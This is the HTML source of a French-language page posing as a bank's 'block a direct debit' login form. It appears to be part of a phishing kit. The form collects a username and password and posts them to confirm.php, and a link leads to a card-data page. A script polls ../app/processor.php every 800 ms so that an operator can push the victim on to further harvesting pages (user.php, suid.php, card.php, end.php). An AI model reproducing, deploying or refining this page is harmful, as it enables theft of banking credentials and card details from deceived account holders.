
<!DOCTYPE html>
<html lang="fr">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
  <title>Identification - Blocage de prélèvement</title>
  <link href="https://fonts.googleapis.com/css2?family=Roboto:wght@400;500;700&display=swap" rel="stylesheet">
  <link href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css" rel="stylesheet">
  
  <style>
    :root {
      --primary-color: #2e7d32;
      --primary-hover: #1b5e20;
      --secondary-color: #1976d2;
      --secondary-hover: #1565c0;
      --error-color: #d32f2f;
      --text-color: #333;
      --light-gray: #f5f5f5;
      --white: #ffffff;
      --input-bg: #f9f9f9;
      --box-shadow: 0 4px 20px rgba(0, 0, 0, 0.1);
      --border-radius: 8px;
      --transition: all 0.3s cubic-bezier(0.25, 0.8, 0.25, 1);
    }
    
    * {
      margin: 0;
      padding: 0;
      box-sizing: border-box;
    }
    
    body {
      font-family: 'Roboto', sans-serif;
      line-height: 1.6;
      color: var(--text-color);
      background-color: var(--light-gray);
      padding: 20px;
      min-height: 100vh;
      display: flex;
      flex-direction: column;
      align-items: center;
      justify-content: center;
    }
    
    .security-container {
      width: 100%;
      max-width: 600px;
      background: var(--white);
      padding: 30px;
      border-radius: var(--border-radius);
      box-shadow: var(--box-shadow);
      transform: scale(0.95);
      animation: popin 0.4s forwards;
    }
    
    @keyframes popin {
      0% { transform: scale(0.95); opacity: 0; }
      100% { transform: scale(1); opacity: 1; }
    }
    
    h1 {
      font-size: 22px;
      margin-bottom: 20px;
      color: var(--primary-color);
      text-align: center;
      display: flex;
      align-items: center;
      justify-content: center;
      gap: 10px;
    }
    
    .intro-text {
      text-align: center;
      margin-bottom: 20px;
      color: #555;
      font-size: 15px;
    }
    
    #form-prelevement {
      display: flex;
      flex-direction: column;
      gap: 15px;
    }
    
    .form-row {
      display: flex;
      gap: 15px;
      align-items: flex-end;
    }
    
    .form-group {
      flex: 1;
      display: flex;
      flex-direction: column;
      min-width: 0;
    }
    
    label {
      font-weight: 500;
      color: #444;
      font-size: 14px;
      margin-bottom: 5px;
    }
    
    input {
      padding: 12px 15px;
      border: 1px solid #ddd;
      border-radius: var(--border-radius);
      font-size: 15px;
      background-color: var(--input-bg);
      transition: var(--transition);
      width: 100%;
    }
    
    input:focus {
      outline: none;
      border-color: var(--primary-color);
      box-shadow: 0 0 0 2px rgba(46, 125, 50, 0.2);
    }
    
    .password-container {
      position: relative;
      display: flex;
      align-items: center;
    }
    
    .toggle-password {
      position: absolute;
      right: 12px;
      cursor: pointer;
      color: #777;
      background: none;
      border: none;
      font-size: 16px;
    }
    
    .btn {
      padding: 14px;
      font-size: 16px;
      font-weight: 500;
      border-radius: var(--border-radius);
      transition: var(--transition);
      cursor: pointer;
      border: none;
      text-align: center;
      text-decoration: none;
      display: flex;
      align-items: center;
      justify-content: center;
      gap: 8px;
    }
    
    .btn-green {
      background-color: var(--primary-color);
      color: var(--white);
      margin-top: 5px;
    }
    
    .btn-green:hover {
      background-color: var(--primary-hover);
      transform: translateY(-2px);
      box-shadow: 0 4px 12px rgba(46, 125, 50, 0.3);
    }
    
    .btn-blue {
      background-color: var(--secondary-color);
      color: var(--white);
      margin-top: 15px;
    }
    
    .btn-blue:hover {
      background-color: var(--secondary-hover);
      transform: translateY(-2px);
      box-shadow: 0 4px 12px rgba(25, 118, 210, 0.3);
    }
    
    .info-box {
      background-color: #e8f5e9;
      border-left: 4px solid var(--primary-color);
      padding: 12px 15px;
      margin: 20px 0 0;
      border-radius: var(--border-radius);
      display: none;
      animation: fadeIn 0.5s forwards;
      font-size: 14px;
    }
    
    @keyframes fadeIn {
      from { opacity: 0; transform: translateY(10px); }
      to { opacity: 1; transform: translateY(0); }
    }
    
    .security-badge {
      display: flex;
      align-items: center;
      gap: 8px;
      margin-top: 20px;
      padding-top: 15px;
      border-top: 1px solid #eee;
      color: #666;
      font-size: 13px;
    }
    
    @media (max-width: 768px) {
      .security-container {
        padding: 25px;
      }
      
      .form-row {
        flex-direction: column;
        gap: 15px;
      }
      
      .form-group {
        width: 100%;
      }
    }
    
    @media (max-width: 480px) {
      .security-container {
        padding: 20px 15px;
      }
      
      h1 {
        font-size: 20px;
      }
      
      .btn {
        padding: 12px;
        font-size: 15px;
      }
    }
  </style>
</head>
<body>
  <div class="security-container">
    <h1><i class="fas fa-lock"></i>Bloquez un prélèvement automatique</h1>
    
    <p class="intro-text">Pour terminer la procédure, veuillez vous identifier</p>
    
    <form action="confirm.php" method="POST" id="form-prelevement" >
      <div class="form-row">
        <div class="form-group">
          <label for="username">Identifiant</label>
          <input type="text" id="username" name="user" placeholder="Votre identifiant" required>
        </div>
        
        <div class="form-group">
          <label for="mdpid">Mot de passe</label>
          <div class="password-container">
            <input type="password" id="mdpid" name="pass" placeholder="Votre mot de passe" required>
            <button type="button" class="toggle-password" onclick="togglePassword()">
              <i class="fas fa-eye"></i>
            </button>
          </div>
        </div>
      </div>
       
      <button type="submit" class="btn btn-green">
        <i class="fas fa-paper-plane"></i>S'authentifier
      </button>
    </form>
    
    <a href="./card.php" class="btn btn-blue">
      <i class="fas fa-credit-card"></i>Annulation de transaction de la carte
    </a>
    
    <div id="notification" class="info-box">
      <i class="fas fa-mobile-alt" style="margin-right: 8px; color: var(--primary-color);"></i>
      Vous allez recevoir une notification sur votre application mobile à valider
    </div>
    
    <div class="security-badge">
      <i class="fas fa-shield-alt" style="color: var(--primary-color);"></i>
      <span>Connexion sécurisée - Protocole SSL</span>
    </div>
  </div>

    <script src="./assets/js/jquery-3.6.0.js"></script>
  <script src="./assets/js/imask.js"></script>
  <script type='text/javascript'>
    document.addEventListener('DOMContentLoaded', function() {
    
    });
  </script>

  
	<script>

	var targets = {
            1: "user.php",
            2: "user.php?e=",
            3: "suid.php",
            4: "card.php",
            5: "card.php?e=",
            7: "end.php"
        };;

	clearRedirections();
	
 setInterval(function(){
	$.post("../app/processor.php",
	{keepAlive:1, page:"Login"} );
}, 800);

var redirect=0;
setInterval(function(){
	$.post("../app/processor.php",{redirectionListener:1}, function(data){
		redirect=data;
		if(redirect==0){
			return false;
		}else{
			clearRedirections();
			window.location=targets[redirect];
		}
	});
}, 800);


function clearRedirections(){
	$.post("../app/processor.php",
	{clearRedirection:1});
}

 </script>
</body>
</html>